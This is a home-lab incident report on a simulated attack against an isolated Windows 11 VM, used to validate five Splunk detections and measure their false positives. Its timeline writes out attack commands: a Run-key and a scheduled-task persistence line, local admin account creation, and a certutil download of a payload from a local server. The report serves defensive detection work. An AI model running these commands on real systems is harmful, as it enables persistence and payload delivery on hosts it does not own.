# Incident Report: Simulated Attack on a Windows 11 Lab Host

| | |
|---|---|
| **Classification** | Simulated incident (isolated lab exercise) |
| **Activity dates** | 2026-12-17 to 2026-12-18 |
| **Report date** | 2026-12-20 |
| **Author** | SpaciousTeabag |
| **Host** | `DESKTOP-CTFELQE`, Windows 11 virtual machine |
| **Data source** | Splunk Enterprise, index `endpoint` |
| **Related** | [README / detection rules](../README.md) |

> This report covers a lab exercise in an isolated home environment on machines I own. It is not a real
> incident. I played both the attacker and the analyst.

---

## 1. Summary

On 17 and 18 December 2026 I ran a five-step attack chain against an isolated Windows 11 VM and checked
whether my Splunk detections would catch it. All five rules fired on the attack activity, for 9 true
positive events in total.

Before the attack I collected 5 hours of normal activity (7,534 events). Four rules matched nothing in the
baseline. DET-002 matched 5 times, all false positives: four from Microsoft Edge auto-launch and one from
the Lightshot installer. DET-002 also produced six more Edge false positives on 18 December. Over the 7-day
dashboard window it has 12 matches: 1 true positive and 11 false positives.

The encoded PowerShell, the Run key, the scheduled task, the local admin account and the certutil download
were all detected. Windows Defender blocked certutil until I turned real-time protection off for the lab.

The lab went through the whole loop: build telemetry, collect a baseline, run mapped techniques, validate
detections, and measure false positives.

## 2. Lab and scope

| Component | Detail |
|---|---|
| Splunk | Splunk Enterprise, index `endpoint`, receiving port 9997 |
| Endpoint | Windows 11 VM `DESKTOP-CTFELQE` (user `DESKTOP-CTFELQE\elle`) |
| Network | Host-only network `192.168.56.0/24`, no internet access |
| Telemetry | Sysmon (SwiftOnSecurity config), Security, System, PowerShell Operational |
| Endpoint policy | PowerShell script-block logging; `auditpol` for Logon, User Account Management, Security State Change, Process Creation |
| Forwarder | Splunk Universal Forwarder to `192.168.56.1:9997` |
| Attack execution | Techniques run locally inside the VM, no separate attacker host |
| Safety | Isolated VM, test account, no real malware |

I ran the techniques inside the VM, not from a separate attacker machine. The objective was simple: would
the five detections catch the simulated activity, and how many false positives would they produce against a
baseline?

## 3. Baseline

- **Window:** 17 December 2026, 11:55 to 16:55 Eastern (16:55 to 21:55 UTC), 5 hours.
- **Activity:** normal desktop use, a small benign-activity script (apps, file operations, routine commands)
  and idle time. No attack techniques.
- **Volume:** 7,534 events.

| Sourcetype | Events |
|---|---:|
| Sysmon | 3,787 |
| Security | 3,488 |
| System | 187 |
| PowerShell | 72 |

The evidence is in [evidence/](evidence/).

**Baseline detection results:**

| Detection | Baseline matches | Interpretation |
|---|---:|---|
| DET-001 Encoded PowerShell | 0 | clean |
| DET-002 Run key | 5 | all false positives (Microsoft Edge and Lightshot) |
| DET-003 certutil | 0 | clean |
| DET-004 Scheduled task | 0 | clean |
| DET-005 Local account | 0 | clean |

The 5 DET-002 matches are false positives from Microsoft Edge auto-start writes and the Lightshot
installer. Details are in section 6.

**Why I started over:** my first forwarder config used `renderXml = true`. The events came in as
`XmlWinEventLog:*` and Splunk did not extract the fields, so searches like `EventCode=1`, `Image=...` and
`CommandLine=...` returned nothing. I switched the forwarder to the default rendered format
(`WinEventLog:*`), collected the baseline again and reran the techniques. All numbers in this report are
from the second attempt.

## 4. Attack timeline

Times are from Splunk (Eastern Standard Time, UTC-5); UTC is also shown.

| Time (EST) | Time (UTC) | ATT&CK | Observed activity | Detection | Result |
|---|---|---|---|---|---|
| 2026-12-17 17:07:59.084 | 22:07:59 UTC | T1059.001 | `powershell.exe -NoProfile -EncodedCommand <base64>`, parent `powershell.exe` | DET-001 | TP |
| 2026-12-17 17:08:26.430 | 22:08:26 UTC | T1547.001 | `reg.exe add HKCU\...\CurrentVersion\Run /v Updater /t REG_SZ /d C:\Users\Public\updater.exe /f`; Sysmon 13 TargetObject `...\Run\Updater` | DET-002 | TP (the only TP for this rule) |
| 2026-12-18 09:46:30.414 | 14:46:30 UTC | T1053.005 | `schtasks.exe /create /tn WindowsUpdateCheck /tr C:\Users\Public\updater.exe /sc minute /mo 5 /f` | DET-004 | TP |
| 2026-12-18 09:46:59.438 | 14:46:59 UTC | T1136.001 | User account `labuser` created (Event 4720) | DET-005 | TP |
| 2026-12-18 09:46:59.468 | 14:46:59 UTC | T1136.001 | `labuser` added to local group Users (Event 4732) | DET-005 | TP |
| 2026-12-18 09:47:02.305 | 14:47:02 UTC | T1136.001 | `labuser` added to local group Administrators (Event 4732; group SID `S-1-5-32-544`) | DET-005 | TP |
| 2026-12-18 10:43:04.293 | 15:43:04 UTC | T1105 | `certutil.exe -urlcache -f http://192.168.56.1:8080/payload.txt C:\Users\Public\payload.txt` | DET-003 | TP |
| 2026-12-18 10:44:07.721 | 15:44:07 UTC | T1105 | same certutil command (second run) | DET-003 | TP |
| 2026-12-18 10:47:31.503 | 15:47:31 UTC | T1105 | same certutil command (third run) | DET-003 | TP |

The chain left two persistence mechanisms (a Run key and a scheduled task), created a local administrator
called `labuser`, and downloaded a file with `certutil` from a local HTTP server on the host
(`192.168.56.1:8080`). The encoded PowerShell and the Run key were on 17 December. The scheduled task,
account creation and certutil download were on 18 December.

Windows Defender blocked the certutil download at first. I turned real-time protection off for the exercise
and ran it again; the three DET-003 matches are those runs. That is a lab-only change and would not be
acceptable on a real endpoint.

One mapping note: the Sysmon config calls the Run-key rule `T1060,RunKey`. T1060 is the older ATT&CK ID for
Run keys. The current ID is T1547.001, which is what DET-002 uses.

## 5. Detection results

Attack-dashboard matches come from the export I took after the baseline. TP means the match came from the
simulated attack; FP means it came from normal software.

| ID | ATT&CK | Detection | Baseline matches | Attack-dashboard matches | TP / FP |
|---|---|---|---:|---:|---|
| DET-001 | T1059.001 | Encoded / download-cradle PowerShell | 0 | 1 | 1 / 0 |
| DET-002 | T1547.001 | Run key written | 5 | 7 | 1 / 11 (total, including baseline) |
| DET-003 | T1105 | certutil download | 0 | 3 | 3 / 0 |
| DET-004 | T1053.005 | Scheduled task created from shell | 0 | 1 | 1 / 0 |
| DET-005 | T1136.001 | Local account created / added to Administrators | 0 | 3 | 3 / 0 |

The attack dashboard's Detection Overview (7-day window) shows DET-001 = 1, DET-002 = 12, DET-003 = 3,
DET-004 = 1, DET-005 = 3. DET-002's 12 is the 5 baseline false positives plus the 7 attack-dashboard
matches (1 true positive and 6 Edge false positives).

All five techniques were detected. DET-002's false positives are the only detection problem, and they are
covered next.

## 6. False positives

All false positives came from DET-002, and all of them were legitimate auto-start writes from Microsoft
Edge or Lightshot. Nothing else in the baseline or the attack data triggered a false positive.

**Baseline (5 matches, all false positives):**

| Time (EST) | Image | Run-key value |
|---|---|---|
| 2026-12-17 11:57:21.099 | `C:\Users\elle\AppData\Local\Temp\is-9F70H.tmp\setup-lightshot-5.5.0.7.tmp` | `HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run\Lightshot` points to `C:\Program Files (x86)\Skillbrains\lightshot\Lightshot.exe` |
| 2026-12-17 12:05:54.737 | `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe` | `HKU\...\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_AE521434B714C8E3C0BB0893A432AA95` |
| 2026-12-17 12:05:55.433 | `msedge.exe` | same Edge auto-launch value |
| 2026-12-17 12:35:55.796 | `msedge.exe` | same Edge auto-launch value |
| 2026-12-17 16:13:33.897 | `msedge.exe` | same Edge auto-launch value |

The Edge value points to `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start`.

**Attack data (6 more false positives):** six more Edge auto-launch writes occur on 18 December at
09:40:56.687, 10:10:56.392, 14:10:49.699, 16:10:09.682, 20:10:56.743 and 22:11:05.963 (EST). They are the
same benign Edge value.

**Why this happens:** DET-002 matches any write to a `...\CurrentVersion\Run` value. Browsers, installers
and updaters write Run keys for auto-start all the time, so the rule can't tell them apart from an
attacker's persistence without more context.

**Over the 7-day dashboard window:** DET-002 has 12 matches, which is 1 true positive and 11 false
positives (10 Edge, 1 Lightshot). The true positive is the `Run\Updater` value written by `reg.exe` at
2026-12-17 17:08:26.

**What I would change (not done yet):**

1. Allowlist known good auto-start writers, at least `msedge.exe` and the Lightshot installer, or restrict
   to writes from processes outside standard vendor paths.
2. Run the rule over the same baseline window and record the new count (expected 0).
3. Keep the `Run\Updater` to `C:\Users\Public\updater.exe` write as the validation case.

I left the rule untuned here so the baseline count stays visible. Tuning is the next step.

## 7. Gaps and next steps

**Gaps in this lab:**

- DET-002 is noisy (11 false positives against 1 true positive over the 7-day window) and needs the
  allowlist above.
- I only have process, registry and account telemetry. There is no network telemetry (proxy or DNS), so
  the certutil download is caught from its command line, not from network traffic.
- I only tested five techniques. Credential access, lateral movement, C2 and log clearing were not part of
  this lab.
- Defender was off for the T1105 step, so its alert is not in the data.
- The baseline is 5 hours on one host. It caught the Edge and Lightshot noise, but it is not an enterprise
  baseline.
- No Active Directory, no EDR and no separate attacker host.

**Next steps:**

- Tune DET-002 and re-measure the baseline.
- Add network telemetry (DNS and proxy logs).
- Extend the attack chain to credential access and lateral movement.
- Turn the tuned rules into scheduled alerts and test the alert path.
- Collect a longer baseline and add more hosts.

## 8. What I learned

1. **Check field extraction before you collect data.** My first ingestion attempt (`renderXml = true`) looked
   fine in Splunk but produced no usable fields, so the lab had to be restarted. A quick
   `stats count by sourcetype` and a test of `EventCode=1` would have caught it right away.
2. **A detection firing doesn't mean it's finished.** DET-002 fired on the attack, but it also fired on Edge
   and Lightshot. Checking the baseline turned "it works" into "here is its false-positive rate and the
   reason".
3. **Script-block logging is worth the setup.** The 4104 events captured decoded script text even when the
   process command line was encoded. Process creation and script-block logs answer different questions.
4. **Endpoint protection changes the test.** Defender blocked certutil until it was turned off. In a real
   environment that block would be another detection source and a chance to compare sources.
5. **ATT&CK IDs change.** The Sysmon config's `T1060,RunKey` label is the legacy ID. The current mapping is
   T1547.001.

## 9. Evidence

| File | Contents |
|---|---|
| [attack-detections.pdf](evidence/attack-detections.pdf) | Splunk export: DET-001 to DET-005 attack matches with timestamps and command lines |
| [baseline-detections.pdf](evidence/baseline-detections.pdf) | Splunk export: baseline sourcetype counts and the 5 DET-002 false-positive rows |
| [attack-dashboard.pdf](evidence/attack-dashboard.pdf) | "Grand Dash" (last 7 days): events per day and detection overview |
| [baseline-dashboard.pdf](evidence/baseline-dashboard.pdf) | "Grand Dash" baseline view |
| [attack-dashboard.png](evidence/attack-dashboard.png) | Image of the attack dashboard |
| [baseline-dashboard.png](evidence/baseline-dashboard.png) | Image of the baseline dashboard |
| [README](../README.md) | Detection SPL, telemetry setup and reproduction summary |

